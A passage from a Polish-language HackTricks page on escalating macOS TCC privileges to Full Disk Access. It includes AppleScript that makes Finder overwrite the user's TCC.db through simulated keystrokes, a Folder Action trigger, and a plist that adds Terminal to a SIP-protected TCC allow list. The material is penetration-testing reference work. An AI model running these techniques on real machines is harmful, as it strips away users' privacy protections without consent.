    set scriptPath to homeFolder & "Library:Scripts:Folder Action Scripts:script.scpt"

    -- Create or get the Folder Action for the Desktop
    if not (exists folder action folderPath) then
        make new folder action at end of folder actions with properties {name:folderPath, path:folderPath}
    end if
    set myFolderAction to folder action folderPath

    -- Attach the script to the Folder Action
    if not (exists script scriptPath of myFolderAction) then
        make new script at end of scripts of myFolderAction with properties {name:scriptPath, path:scriptPath}
    end if

    -- Enable the Folder Action and the script
    enable myFolderAction
end tell
EOD

# File operations in the folder should trigger the Folder Action
touch "$HOME/Desktop/file"
rm "$HOME/Desktop/file"
```

### <span class="translation-source-anchor" id="automation-se--accessibility-to-fda"></span>Automatyzacja (SE) + Dostępność w celu uzyskania FDA

Automatyzacja w **`System Events`** + Dostępność (z wykorzystaniem `kTCCServicePostEvent` i `kTCCServiceAccessibility`) pozwalają wysyłać **naciśnięcia klawiszy do procesów**. W ten sposób można wykorzystać Finder do zmiany pliku TCC.db użytkownika lub przyznania FDA dowolnej aplikacji (choć może to wymagać podania hasła).

Przykład nadpisania pliku TCC.db użytkownika przez Finder:

```applescript
-- store the TCC.db file to copy in /tmp
osascript <<EOF
tell application "System Events"
    -- Open Finder
    tell application "Finder" to activate

    -- Open the /tmp directory
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke "/tmp"
    delay 1
    keystroke return
    delay 1

    -- Select and copy the file
    keystroke "TCC.db"
    delay 1
    keystroke "c" using {command down}
    delay 1

    -- Resolve $HOME environment variable
    set homePath to system attribute "HOME"

    -- Navigate to the Desktop directory under $HOME
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke homePath & "/Library/Application Support/com.apple.TCC"
    delay 1
    keystroke return
    delay 1

    -- Check if the file exists in the destination and delete if it does (need to send keystorke code: https://macbiblioblog.blogspot.com/2014/12/key-codes-for-function-and-special-keys.html)
    keystroke "TCC.db"
    delay 1
    keystroke return
    delay 1
    key code 51 using {command down}
    delay 1

    -- Paste the file
    keystroke "v" using {command down}
end tell
EOF
```

### <span class="translation-source-anchor" id="ktccserviceaccessibility-to-fda"></span>`kTCCServiceAccessibility` do FDA\*

Sprawdź tę stronę, aby znaleźć [**payloady wykorzystujące uprawnienia dostępności**](macos-tcc-payloads.md#accessibility) do eskalacji uprawnień do FDA\* lub na przykład uruchomienia keyloggera.

### <span class="translation-source-anchor" id="endpoint-security-client-to-fda"></span>**Klient Endpoint Security do FDA**

Jeśli masz **`kTCCServiceEndpointSecurityClient`**, masz FDA. Koniec.

### <span class="translation-source-anchor" id="system-policy-sysadmin-file-to-fda"></span>System Policy SysAdmin File do FDA

**`kTCCServiceSystemPolicySysAdminFiles`** pozwala **zmienić** atrybut **`NFSHomeDirectory`** użytkownika, co zmienia jego katalog domowy, a tym samym pozwala **obejść TCC**.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="user-tcc-db-to-fda"></span>Baza danych TCC użytkownika do FDA

Uzyskanie **uprawnień do zapisu** w bazie danych **TCC użytkownika** **nie pozwala** przyznać sobie uprawnień **`FDA`**; może je przyznać tylko baza danych systemu.

Możesz jednak **możesz** przyznać sobie uprawnienia **`Automation rights to Finder`** i wykorzystać poprzednią technikę do eskalacji uprawnień do FDA\*.

### <span class="translation-source-anchor" id="fda-to-tcc-permissions"></span>**FDA do uprawnień TCC**

Nazwa **Full Disk Access** w TCC to **`kTCCServiceSystemPolicyAllFiles`**

Nie sądzę, aby była to rzeczywista eskalacja uprawnień, ale na wypadek, gdyby okazało się to przydatne: jeśli kontrolujesz program z FDA, możesz **zmodyfikować bazę danych TCC użytkownika i przyznać sobie dowolne uprawnienia dostępu**. Może to być przydatna technika utrzymywania dostępu na wypadek utraty uprawnień FDA.

### <span class="translation-source-anchor" id="sip-bypass-to-tcc-bypass"></span>**Obejście SIP w celu obejścia TCC**

Systemowa **baza danych TCC** jest chroniona przez **SIP**, dlatego tylko procesy z **określonymi uprawnieniami będą mogły ją modyfikować**. Jeśli więc atakujący znajdzie sposób na **obejście SIP** w odniesieniu do **pliku** (uzyska możliwość modyfikacji pliku chronionego przez SIP), będzie mógł:

- **Usunąć ochronę** bazy danych TCC i przyznać sobie wszystkie uprawnienia TCC. Mógłby na przykład wykorzystać którykolwiek z tych plików:
  - Systemową bazę danych TCC
  - REG.db
  - MDMOverrides.plist

Istnieje jednak inny sposób na wykorzystanie tego **obejścia SIP do obejścia TCC**: plik `/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist` jest listą dozwolonych aplikacji wymagających wyjątku TCC. Jeśli więc atakujący może **usunąć ochronę SIP** z tego pliku i dodać do niego **własną aplikację**, aplikacja ta będzie mogła obejść TCC.\
Na przykład, aby dodać Terminal:

```bash
# Get needed info
codesign -d -r- /System/Applications/Utilities/Terminal.app
```

AllowApplicationsList.plist:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>Services</key>
	<dict>
		<key>SystemPolicyAllFiles</key>
		<array>
			<dict>
				<key>CodeRequirement</key>
				<string>identifier &quot;com.apple.Terminal&quot; and anchor apple</string>
				<key>IdentifierType</key>
				<string>bundleID</string>
				<key>Identifier</key>
				<string>com.apple.Terminal</string>
			</dict>
		</array>
	</dict>
</dict>
</plist>
```

### <span class="translation-source-anchor" id="tcc-bypasses"></span>Obejścia TCC


{{#ref}}
macos-tcc-bypasses/
{{#endref}}



## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Szczegółowa analiza macOS TCC.db - blog Rainforest QA](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive)
- [2] [maclTrack.command - skrypt do śledzenia com.apple.macl (Gist autorstwa brunerd)](https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command)
- [3] [Śledzenie i analiza com.apple.macl](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/)
- [4] [Obchodzenie zabezpieczeń prywatności użytkowników macOS TCC przypadkiem i celowo](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [5] [Zmiana katalogu domowego i obejście TCC, czyli CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [6] [SQL Injection w TCC: i dlaczego (prawdopodobnie) nie stanowiło zagrożenia dla bezpieczeństwa (tym razem)](https://wts.dev/posts/tcc-sql-injection/)
- [7] [Lokalizacja i pozyskiwanie TCC.db w macOS](https://www.tccparser.com/en/blog/tcc-db-location-acquisition)
- [8] [Konfigurowanie macOS App Sandbox](https://developer.apple.com/documentation/xcode/configuring-the-macos-app-sandbox)
- [9] [Uprawnienie do korzystania z kamery](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.device.camera)
- [10] [Ustawienia ładunku zarządzania urządzeniami Privacy Preferences Policy Control dla urządzeń Apple](https://support.apple.com/guide/deployment/privacy-preferences-policy-control-payload-dep38df53c2a/web)
- [11] [Analiza włamania do macOS od przynęty do przejęcia systemu](https://www.microsoft.com/en-us/security/blog/2026/04/16/dissecting-sapphire-sleets-macos-intrusion-from-lure-to-compromise/)

{{#include ../../../../banners/hacktricks-training.md}}
